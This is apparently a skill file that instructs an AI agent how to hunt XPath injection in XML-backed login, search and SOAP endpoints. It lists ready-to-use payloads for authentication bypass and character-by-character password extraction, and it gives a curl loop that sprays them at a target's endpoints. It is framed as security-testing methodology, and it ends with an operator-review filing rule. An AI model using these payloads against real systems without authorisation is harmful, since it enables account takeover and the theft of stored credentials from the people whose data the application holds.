---
name: hunt-xpath
part: test
description: "Hunt XPath injection in XML-backed search, login, SOAP and query endpoints. Covers auth bypass, boolean and substring extraction, error-based leaks and blind enumeration, with parser-differential tests. 中文触发词：XPath注入、XML查询、布尔盲注、认证绕过"
author: Muhammad Arslan Akhtar
license: MIT
platforms: [linux]
---

# hunt-xpath: XML query injection

## MISSION
Find user input concatenated into an XPath expression, then prove a changed query result: authentication bypass, hidden node access, or character-by-character extraction.

## IRON RULES
1. Confirm the backend uses XML or XPath: SOAP, XML search, legacy enterprise apps, config-driven auth.
2. Test syntax errors first; an XPath error reveals the engine and the query shape.
3. A quote imbalance is a lead; a boolean change is evidence.
4. Use a true and false pair for every blind claim.
5. Extract with `substring`, `string-length`, `count` and `name`, one character at a time.
6. Test both element and attribute contexts.
7. A generic 500 is not proof; compare the true/false pair.

## DEPTH CONTRACT
- **L1** input reflection → **L2** syntax error → **L3** boolean differential → **L4** node or attribute extraction → **L5** auth bypass or data read.
- Exhaustion: every XML-consuming field tested in string, numeric and attribute context.
- Re-entry: new XML endpoint, new SOAP action, new search filter.

## PAYLOADS
```text
' or '1'='1
' or '1'='2
admin' or '1'='1' or 'x'='x
'] | //* | //*['
'] | //user[position()=1] | //*['
' and substring(//user[1]/password,1,1)='a
' and string-length(//user[1]/password)>5
```

Double-quote and XML contexts:

```text
" or "1"="1
" or "1"="2
<filter><user>admin' or '1'='1</user></filter>
```

Use the double-quote pair when the sink concatenates inside `"..."`, and the SOAP/XML body when the parameter is an element, not a query string.

## PIPELINE
```bash
T=target.tld; O="$HOME/recon/$T"; X="$O/xpath"; mkdir -p "$X"
for u in "https://$T/search?q=test" "https://$T/login" "https://$T/api/find"; do
  for p in "'" "' or '1'='1" "' or '1'='2"; do
    code=$(curl -sk -o "$X/body" -w '%{http_code} %{size_download}' --get --data-urlencode "q=$p" "$u")
    printf '%s\t%s\t%s\n' "$u" "$p" "$code" >> "$X/booleans.tsv"
  done
done
```

## GATES
| Gate | Signal | Action |
|---|---|---|
| A | no syntax error | try attribute context, numeric context, XML body |
| B | true and false same size | use a different predicate or timing |
| C | extraction blocked | encode quotes, use `concat` or `substring` |
| D | auth bypass | record the identity and the protected page |
| E | SOAP endpoint | test header and body nodes separately |

## OUTPUT
```
$O/xpath/booleans.tsv
$O/xpath/body
```

## HANDOFF
Data exposure -> `info-disclosure`; auth bypass -> `identity-impersonation`; report -> `report-director`.

## FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit, send or share the report, an email, a message or a link.
- Prepare the package and stop at READY_FOR_OPERATOR_REVIEW.
